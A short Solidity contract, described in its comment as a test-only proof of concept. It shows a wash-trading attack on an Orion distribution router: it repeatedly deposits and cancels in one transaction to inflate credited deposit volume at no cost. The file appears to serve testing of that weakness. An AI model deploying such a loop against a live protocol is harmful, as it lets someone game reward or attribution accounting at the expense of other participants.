// SPDX-License-Identifier: BSD-3-Clause
pragma solidity ^0.8.34;

import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import { IOrionVault } from "@orion-finance/protocol/contracts/interfaces/IOrionVault.sol";
import { IOrionDistributionRouter } from "../depositors/interfaces/IOrionDistributionRouter.sol";

/// @dev Test-only PoC: inflates `DistributionDeposit` volume at zero cost by depositing via the router and
/// cancelling in the same transaction (funds are returned in full). Same shape as a flash-loan funded loop.
contract RouterWashAttacker {
    function wash(address router, address vault, bytes32 distributorId, uint256 assets, uint256 rounds) external {
        IERC20 asset = IERC20(IOrionVault(vault).asset());
        asset.approve(router, type(uint256).max);
        for (uint256 i; i < rounds; ++i) {
            IOrionDistributionRouter(router).requestDepositWithDistribution(
                vault,
                distributorId,
                assets,
                address(this)
            );
            IOrionVault(vault).cancelDepositRequest(assets);
        }
    }
}
